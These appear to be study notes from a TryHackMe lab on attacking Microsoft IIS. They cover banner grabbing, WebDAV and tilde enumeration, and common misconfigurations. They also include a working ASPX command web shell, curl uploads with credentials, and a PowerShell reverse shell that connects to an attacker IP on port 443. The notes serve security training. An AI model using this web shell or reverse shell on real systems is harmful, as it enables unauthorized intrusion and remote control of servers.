
# Introduction
- IIS is installed on virtually every Windows Server running a web application, intranet portal, or REST API
- IIS is tightly integrated with Windows authentication, active directory, and the .NET runtime, which makes it a high value initial access target
- **Lazarus Group** exploited IIS servers in 2023 to gain initial access and distribute malware
- HAFNIUM deployed ASPX web shells on IIS during Exchange ProxyLogon campaign in 2021

# IIS Fingerprinting and Enumeration
- IIS version tells you which CVEs apply
![IIS_server](/images/Tryhackme/iis.png)

![IIS_server](/images/Tryhackme/iisworking.png)

## HTTP Banner Grabbing
- The fastest way to fingerprint IIS is to read the response headers
- IIS includes Server header in every response
    ```
    curl -I http://machine_ip
    ```

## WebDAV detection with Options
- Web Distributed Authoring and Versioning(WebDAV) is an HTTP extension that adds file management verbs: **PUT(upload), DELETE, COPY, MOVE, PROPFIND, and LOCK**
- HTTP **OPTIONS** method ask server to return its supported methods
    ``` 
    curl -X OPTIONS http://mchine_ip -sv 2>&1 | grep -E "Allow:|DAV"
    ```
    - If **Allow** list only contains **GET, HEAD, POST, and OPTIONS** means WebDAV is off
    - When you see **PUT, MOVE, and DAV 1,2**, WebDAV is enabled and you should test it for write access

## Testing what file types can be uploaded and executed         
- Knowing WebDAV is not enough, you need to know whether you can upload files and, critically, whether uploaded files are executed
- Approach is straightforward: **PUT** a test file, then **GET** it and observe the response
- **200** with output means server executed it, **200** with you raw file content means it was served statically
    ```
    curl -s -o /dev/null -w "PUT aspx: %{http_code}\n" -X PUT --data '<%@ Page Language=Jscript%><%Response.Write(1+1)%>' http://10.49.157.103/webdav/test.aspx
    ```
![WEBDAV_screenshot](/images/Tryhackme/webdav.png)


# IIS Tilde(Short Filename) Enumeration
- The IIS tilde enumeration technique leaks the names of files and directories that standard browsing and directory brute-forcing would never find.

## The 8.3 short Filename problem
- Windows inherited 8.3 filename format from DOS
- Here, filename can have at most 8 characters for the name and 3 for the extension
- This is default until newer server builds and cloud images disable it
- Conversion rule
    - Take first 6 characters of long name
    - Append **~1** (or **~2**, **~3** if there is a collision)
    - Keep first 3 characters of the extension
    - E.g **BackupFiles** becomes **Backup~1**, **AdminPortal1** becomes **AdminI~1**, **users_backup.xlsx** becomes **users_~1.xls**
    ![tilde_screenshot](/images/Tryhackme/iistilde.png)

## How Vulnerability works?
- When IIS receives request with **~** character in path, it responds differently depending on it matches a real short name or not.
- Path that matches real file or directory returns different HTTP status code or response size than path that matches nothing
- For example, if scanner determines that **/BACKUP~1/** returns **404** with a slightly different response body than **/ZZZZZZ~1**, it knows **BACKUP~1** exists
- This vulnerability was first publicly disclosed in 2012 discovered in 2010 which affects IIS 5.x through IIS10.0, including current versions on Server 2022
- Recommended mitigation is to disable 8.3 filename creation in Windows registry

## Scanning with iis_shortname_scan.py
- It's a python tool that probes server character by character and reconstructs short names from the response differences
```
python3 iis_shortname_scan.py http://machine_ip/
```

## What short name tells you?
![shortname](/images/Tryhackme/shortname.png)

## Enumerating the Discovered Directory
- Short name **backup~1** tells you that directory name starts with **backup**
- IIS doesn't serve content via short-name URL path directly, scanner exploits response differences, not direct resolution
```
curl http://machine_ip/BackupFiles/
```
- Directory listing is enabled and reveals one file **webdav_notes.txt**
- In real engagement we need to try several completions like **/backup/**, **/BackupFiles/**, **/backup_data/** or use wordlist against the confirmed 6-character prefix
```
curl http://machine_ip/BackupFiles/webdav_notes.txt
```



# WebDAV Exploitation: Uploading an ASPX Shell
## Three conditions for a successful shell upload
    1. WebDAV is enabled on the target directory
    2. Valid credentials with write permission on the WebDAV directory
    3. Script Execute is set, IIS passes **.aspx** request to the ASP.NET handler rather than serving them as static content

## Preparing the ASPX Shell
- Save following as **cmd.aspx**. It accepts as **cmd** query parameter, runs it through **cmd.exe** and returns the output
```
<​%@ Page Language="C#" %​>
<​% 
  string cmd = Request.QueryString["cmd"];
  if (!string.IsNullOrEmpty(cmd)) {
    var proc = new System.Diagnostics.Process();
    proc.StartInfo.FileName = "cmd.exe";
    proc.StartInfo.Arguments = "/c " + cmd;
    proc.StartInfo.UseShellExecute = false;
    proc.StartInfo.RedirectStandardOutput = true;
    proc.Start();
    Response.Write("<pre>" + proc.StandardOutput.ReadToEnd() + "</pre>");
  }
%​>
```

## Uploading the Shell
- IIS protects the **/webdav/** directory with windows Authentication
- Anonymous user can only read(**GET**), but write operations (**PUT, DELETE, MOVE**) require valid Windows identity
- NTLM proves that identity without transmitting the plaintext password(**--ntlm** tells use this handshake protocol for authentication)
```
curl -v --ntlm -u 'webdav_user:P@ssw0rd!123' -T cmd.aspx http://machine_ip/webdav/cmd.aspx
```

## Confirming Execution
- Request shell with a test command
```
curl "http://machine_ip/webdav/cmd.aspx?cmd=whoami"
```
- If you get blank response or  500 error, Script Execute permission is not set


# ASPX Web Shells
- Once shell uploaded, the next step is to interact with it and understand what you have

## What an ASPX Web shell Is
- ASPX web shell is ASP.NET file hosted on web server that accepts attacker input via HTTP and executes it under server process
- From server perspective, it is just **.aspx** page
- From attacker perspective, it is remote command interface
- When IIS receives request for **cmd.aspx**, it passes file to ASP.NET handler
- Handler compiles and executes the code inside **w3wp.exe**, the IIS worker process
- This code runs under Application Pool Identity
- An app pool running as **ApplicationPoolIdentity** has limited system access but inherits **SeImpersonatePrivilege**
- An app pool running as Domain admin or SYSTEM would give shell immediate high privileges

## Step 1: Execute commands through the shell
- With **cmd.aspx** uploaded to **/webdav/**, you can run commands by passing them as **cmd** query parameter
```
curl "http://machine_ip/webdav/cmd.aspx?cmd=whoami"
```
- Try few more commands
```
curl "http://10.48.138.215/webdav/cmd.aspx?cmd=hostname"
curl "http://10.48.138.215/webdav/cmd.aspx?cmd=ipconfig"
curl "http://10.48.138.215/webdav/cmd.aspx?cmd=dir+C:\\"
```

## Step 2: Escalate to a Reverse Shell
- Command shell through browser is useful but limited
- For interactive access, you want a full reverse shell session
- First, start Netcat with listen port 443
```
nc -lvnp 443
```
- Port 443 is preferred over 4444 because outbound HTTPS traffic is almost never blocked by enterprise firewall
- Next, construct PowerShell reverse shell command and pass it through ASPX shell
```
powershell -NoP -NonI -W Hidden -Exec Bypass -c `
"$client = New-Object System.Net.Sockets.TCPClient('{attacker_ip}',443);`
$stream = $client.GetStream();`
[byte[]]$bytes = 0..65535|%{0};`
while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){`
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);`
$sendback = (iex $data 2>&1 | Out-String );`
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';`
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);`
$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};`
$client.Close()""
```
- Next
```
  curl -G "http://10.49.157.160/webdav/cmd.aspx" \
>   --data-urlencode 'cmd=powershell -NoP -NonI -W Hidden -Exec Bypass -c "$client = New-Object System.Net.Sockets.TCPClient('"'"'10.49.120.54'"'"',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + '"'"'PS '"'"' + (pwd).Path + '"'"'> '"'"';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"'  
```
- URL-encode the entire command and pass it as the **cmd** parameter to **cmd.aspx**



# IIS Misconfigurations

## Misconfigurations 1: Directory Listing Enabled
- What it is?
    - When IIS has no default document configured for a directory(no index.html, no default.aspx), and directory browsing feature is enabled, IIS renders file listing instead of returning 403 forbidden error. This is commonly called directory listing

- Why it matters?
    - It directly exposes content of web directories
    - Backup files, configuration exports, uploaded user content, and source code backups become visible and downloadable without any authentication

```
curl http://machine_ip/uploads/
```

## Misconfiguration 2: HTTP PUT and DELETE without Authentication
```
curl -X OPTIONS http://machine_ip/ -sv 2>&1 | grep "Allow:"
```
- If allow header includes PUT or DELETE without any authentication requirement, unauthenticated file upload is possible

## Misconfiguration 3: web.config Exposure
- **web.config** is the ASP.NET application configuration file which contains database connection strings, API keys, SMTP credentials, encryption keys and application settings
- IIS normally blocks **.config** files via request filtering rule or handler mapping that returns a 404
- If that rule is removed or MIME mapping is added incorrectly, **web.config** becomes downloadable
```
curl http://machine_ip/web.config
```

## Misconfiguration 4: Verbose Error Messages
- IIS in development mode returns full .NET stack traces when an application error occurs and traces expose path
```
C:\inetpub\wwwroot\App\Controllers\AccountController.cs
```
- In production, customErrors settings in web.config should be set to On to replace stack traces with a generic error page
```
<system.web>
    <customErrors mode="On">
</system.web>
```
- When customErrors is off, triggering any application error returns a full stack trace to all callers, local and remote
- The ASP.NET default is **RemoteOnly**, which protects remote callers but still exposes traces to localhost

## Misconfiguration 5: trace.axd Left enabled
- ASP.NET includes a built-in diagnostic handler at **trace.axd**, which enabled, visiting **http://target/trace.axd** returns the application trace log for recent requests
- This log can include HTTP headers, form values, session state, cookies, and internal timing data for every recent request to the application
- To check accessible
    ```
    curl http://target_ip/trace.axd
    ```
- In production **trace.axd** should be disabled by setting **<trace enabled="false"/>** in **web.config** but some older IIS deployments leave it on because it was enabled during development and never turned off before going live

## Misconfiguration 6: TRACE method enabled
- HTTP **TRACE** method is different from ASP.NET **trace.axd** handler
- In production, it serves no legitimate purpose and can enable Cross-Site Tracing(XST) attacks
- To check **TRACE** is enabled
    ```
    curl -X TRACE http://machine_ip -sv
    ```
- Modern browser block **TRACE** in XMLHttpRequest, which eliminated the XST attack vector in practice

## Misconfiguration 7: Application pool running as a privileged account
- Default AppPooll identity **ApplicationPoolIdentity** is low privilege
- Sometimes administrators configure AppPools to run as **SYSTEM**, **Administrator**, or domain admin account often to avoid permission errors on file shares or databases
- Check ASPX shell from previous task 5 for AppPool identity 
    ```
    curl "http://machine_ip/webdav/cmd.aspx?cmd=whoami"
    ```


# Automation
- Above all were manual method, Nmap's NSE lets you run all of them in a single scan pass
![nmap_auto](/images/Tryhackme/nmapnse.png)

## Service Version Detection
- Start with version scan before running scripts
    ```
    nmap -sV -p 80 machine_ip
    ```

## Enumerating HTTP Methods
- **http-methods** script automates the **OPTIONS** request you ran manually
```
nmap --script http-methods -p 80 machine_ip
```

## Detecting WebDAV
```
nmap --script http-webdav-scan -p 80 machine_ip
```
- Although scan returns **WebDAV type: Unknown**, but WebDAV is clearly confirmed by the presence of WebDAV specific verbs in Public options line: PROPFIND, PROPPATCH, MKCOL, COPY, MOVE, LOCK, and UNLOCK 

## Identifying authentication requirements
- The **http-ntlm-info** script sends a request to WebDAV path and extracts detailed information from the NTLM challenge response, confirming both authentication type and machine details
    ```
    nmap --script http-ntlm-info --script-args http-ntlm-info.root=/webdav/ -p 80 machine_ip